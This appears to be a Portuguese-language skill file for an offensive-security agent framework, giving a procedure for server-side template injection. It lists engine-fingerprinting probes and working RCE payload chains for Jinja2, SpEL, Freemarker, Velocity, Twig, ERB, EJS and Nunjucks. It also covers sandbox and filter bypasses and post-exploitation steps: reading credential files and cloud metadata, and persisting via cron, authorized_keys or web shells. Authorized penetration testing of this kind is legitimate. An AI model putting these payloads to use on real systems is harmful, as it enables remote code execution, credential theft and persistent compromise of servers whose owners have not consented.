---
name: ssti
description: Injecao de template server-side (Jinja, Mako, Velocity, Freemarker, Thymeleaf, Twig, Handlebars, EJS, ERB) com fingerprint de engine, escape de sandbox e cadeias de gadget ate RCE
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Server-Side Template Injection

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Quando o input do usuario chega a uma template engine como sintaxe, e nao como dado - `{{user_input}}` no Jinja, `${user_input}` no Velocity/SpEL, `<%= user_input %>` no ERB/EJS. O desfecho quase sempre e RCE, porque engine de template existe para avaliar expressao e a maioria vaza o runtime da linguagem hospedeira. A sonda de descoberta e barata (`{{7*7}}`); o que muda por engine e a cadeia de gadget, por isso o fingerprint sustenta todo o resto.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidencia de pe quando houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Primeiro confirme que ha avaliacao (nao reflexao), depois identifique a engine, enumere os globals alcancaveis e so entao monte a cadeia mais curta ate uma primitiva de shell. A linha divisoria entre XSS e SSTI e `{{7*7}}` renderizar `49`; confirme sempre com uma segunda sonda matematica (`{{7*8}}` -> `56`) para descartar coincidencia.

### Superficie

O que chega ao renderer: campo de formulario, query/path/header, cookie, variavel JSON/GraphQL, nome de arquivo e metadata em template de documento, campo de assunto/corpo/seletor em email, endpoint de tema e widget, e Markdown/WYSIWYG renderizado por uma camada de template downstream. O padrao de codigo que habilita a falha e input concatenado numa string de template antes de `render(template_str)`, em vez de passado como variavel de contexto para `render(template_obj, context)`; tambem recurso de "editor de template" para tenant/admin, onde o proprio template e controlavel. Engines no escopo: Jinja2/Mako/Django (Python); Velocity/Freemarker/Thymeleaf+SpEL/JSP EL (Java); Handlebars/Nunjucks/EJS/Pug (Node); ERB/Haml/Slim (Ruby); Twig/Smarty/Blade (PHP); Razor (.NET). Alvos que rendem: pipeline de render de email, gerador de PDF/relatorio, editor de tema de CMS, template de payload de webhook e formatador de resposta de API que interpola string.

### Fingerprint da engine

A sonda diferencial separa as familias - a maioria avalia exatamente um destes:

| Sonda | Renderiza | Familia |
|---|---|---|
| `{{7*7}}` | `49` | Jinja2 / Twig / Nunjucks |
| `{{7*'7'}}` | `7777777` (Jinja) ou `49` (Twig) | separa Jinja de Twig |
| `${7*7}` | `49` | Velocity / Freemarker / SpEL / JSP EL / Thymeleaf |
| `<%= 7*7 %>` | `49` | ERB / EJS |
| `#{7*7}` | `49` | Pug / alguns contextos Ruby |

Sinais secundarios: nome da engine em stack trace, sintaxe de comentario (`{# #}` Jinja vs `<%# %>` ERB vs `{* *}` Smarty) e sintaxe de filtro. Sem saida refletida, confirme por tempo (sleep na linguagem hospedeira), OAST (lookup DNS do payload) ou diff de length/ETag.

### Cadeias por engine

**Jinja2 / Mako (Python).** A caminhada classica por classes - todo objeto expoe sua MRO, que leva a `object`, que expoe toda subclasse carregada, inclusive `subprocess.Popen`:
```jinja
{{''.__class__.__mro__[1].__subclasses__()}}
```
Gadgets quando builtins estao alcancaveis por globals:
```jinja
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```
Mesmo com `SandboxedEnvironment`, lookup por atributo (`|attr('__class__')`) e acesso a `request.environ` podem reintroduzir alcancabilidade. Veja se o contexto expoe `request`, `config` ou `cycler`.

**Velocity / Freemarker / Thymeleaf (Java).** SpEL alcanca `Runtime` pelo operador de tipo `T()`. Atencao: `Runtime.exec()` devolve um `java.lang.Process` cujo `toString()` e `"Process[pid=...]"`, nao o stdout - para saida refletida consuma o `InputStream`:
```spel
${T(java.lang.Runtime).getRuntime().exec('id')}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```
A primeira forma confirma execucao, a com Scanner esta sempre disponivel, a com `IOUtils` e mais curta quando Apache Commons IO esta no classpath. No Freemarker, o gadget canonico devolve a saida direto, se nao estiver em denylist:
```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```
Velocity em geral nao tem `$Runtime` no contexto; a via portavel e reflection na classe string a partir de qualquer objeto alcancavel:
```velocity
#set($s = "")
#set($r = $s.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null))
$r.exec("id")
```
Isso exige o `UberspectImpl` default (sem `SecureUberspector`), e vale a mesma ressalva do `Process.toString()`. SSTI em Thymeleaf exige controle sobre a *fonte* do template (`templateEngine.process(userControlledString, ctx)`, template de email editavel por admin), nao sobre uma variavel ligada - o binding normal do Spring MVC renderiza `${userInput}` como valor, nunca reavaliado. Confundir isso com binding normal gera falso positivo.

**Smarty / Twig / Blade (PHP).** Bypass do sandbox do Twig e por versao. O gadget historico (Twig 1.x) registrava `system` como callback de filtro e invocava:
```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```
Corrigido no Twig 2.x/3.x, onde `_self` devolve o nome do template e nao expoe `.env`; bypass moderno depende das extensoes carregadas e da politica de sandbox ativa. No Smarty, `{php}...{/php}` foi a primitiva historica (removida no Smarty 4); hoje a superficie e invocacao de metodo estatico e reflection do objeto de template (`{$smarty.template_object->smarty->...}`). Blade compila para PHP e cacheia, entao os caminhos perigosos sao de runtime: `Blade::render($userControlledString, ...)`, `Blade::compileString(...)` com input ou bloco `@php` composto a partir de input - os tres sao RCE direta.

**ERB / Haml (Ruby).** Avaliacao direta; backtick e o caminho mais curto que reflete a saida:
```erb
<%= `id` %>
<%= IO.popen('id').read %>
<%= system('id') %>
```
As duas primeiras renderizam o stdout; `system('id')` retorna true/false e imprime no stdout do servidor, nao no HTTP - util so para confirmar execucao. Haml e a mesma superficie em sintaxe diferente.

**Handlebars / Nunjucks / EJS (JavaScript).** EJS avalia JS inline:
```ejs
<%= require('child_process').execSync('id').toString() %>
```
Nunjucks por caminhada de constructor:
```nunjucks
{{range.constructor("return require('child_process').execSync('id')")()}}
```
Handlebars em si e mais restrito, mas helper customizado que passa argumento para `eval`/`Function`/`child_process` reabre a superficie. Prototype pollution amplifica SSTI: com `Object.prototype` poluido, a logica de template pode executar caminho controlado.

### Bypass de sandbox e de filtro

Troque acesso direto por lookup de atributo (`{{x|attr('__class__')}}`), recupere builtin removido por class walk (`{{[].__class__.__base__.__subclasses__()}}`), monte identificador em denylist por concatenacao (`{{('__cl'+'ass__')}}`) e ache o mesmo callable por um nome alias que nao esteja na denylist. Para filtro/parser: variantes de espaco e caixa, camadas de encoding escolhidas para sobreviver ao filtro e decodificar antes do render, jogos de precedencia (`((7)*(7))`, `7**7`) e normalizacao Unicode. Note que o token splitting estilo SQL `/**/` nao funciona no lexer do Jinja em modo de expressao. Para avaliacao encadeada, considere pipeline multi-engine (saida de A alimenta B) e format string aplicada antes do render.

### Primitivas de RCE

Execucao direta por linguagem: Python (`os.system`, `os.popen`, `subprocess`, `__import__('os').system`), Java (`Runtime.getRuntime().exec`, `ProcessBuilder`, `freemarker.template.utility.Execute`), Ruby (backtick, `system`, `Open3.capture2`, `IO.popen`, `%x{}`), Node (`require('child_process').execSync`; `require.main.require(...)` para modulo aninhado - `process.mainModule` e a forma antiga, depreciada desde o Node 14), PHP (`system`, `passthru`, `shell_exec`, backtick). Via indireta: file write no webroot disparado por request seguinte, macro inline que roda no proximo render, gadget de desserializacao invocado pelo template, ou exfiltracao DNS/HTTP quando o shell nao produz saida observavel.

### Pos-exploracao

Dump de ambiente (`env`, `os.environ`, `System.getenv`) por credencial e token; fetch de metadata de cloud (`http://169.254.169.254/latest/meta-data/`, `http://metadata.google.internal/`); leitura de secret no filesystem (`.env`, `.aws/credentials`, `~/.ssh/`); lateral por HTTP interno a partir do host que renderiza; e persistencia por cron, unit systemd, `authorized_keys` ou web shell.

### Validacao

1. Saida avaliada para duas expressoes distintas (`{{7*7}}` -> `49`, `{{7*8}}` -> `56`) para descartar reflexao hard-coded.
2. Acesso a objeto (`{{self.__class__}}`, `${T(java.lang.Class)}`) confirmando reflection em runtime.
3. Efeito colateral observavel: lookup DNS para dominio controlado, sleep com delta mensuravel, arquivo escrito em caminho conhecido.
4. Para RCE: saida de comando capturada na resposta, arquivo escrito ou callback OAST com a saida.
5. Payload minimo - a expressao mais simples que chega a RCE, nao o polyglot inteiro.

### Falsos positivos

- Sintaxe de template refletida literalmente (`{{7*7}}` renderizado como `{{7*7}}`): isso e XSS, nao SSTI.
- Sandbox onde reflection funciona mas os objetos alcancaveis nao expoem nada util (Jinja `SandboxedEnvironment` sem `request`/`config`).
- Engine client-side (Vue, Angular, Mustache no browser): e injecao client-side, impacto diferente.
- Gerador Markdown/static-site que templatiza so no build, sem input chegando la.
- Saida HTML-escapada antes de exibir, mascarando avaliacao como reflexao - confirme com sonda numerica nao-HTML.

### Impacto

RCE no host que renderiza (o desfecho padrao), exfiltracao server-side por cadeia de gadget, roubo de credencial de cloud pelo servico de metadata, movimento lateral para servico interno alcancavel, backdoor persistente e comprometimento de build/supply chain quando o conteudo templatizado e artefato de build.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
